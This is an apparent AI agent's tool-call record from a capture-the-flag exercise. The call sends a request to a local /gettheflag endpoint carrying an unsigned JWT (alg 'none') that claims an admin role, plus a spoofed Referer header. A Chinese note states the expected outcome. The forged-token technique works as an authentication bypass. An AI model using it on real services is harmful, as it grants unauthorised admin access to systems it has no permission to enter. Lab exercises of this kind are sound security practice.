# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若Referer触发flag返回则200含flag；否则切换browser完整登录流程","directly_call_identifier":"gettheflag_with_referer","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.\nReferer: http://127.0.0.1:5003/profile","https":"auto","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/gettheflag"}}
```

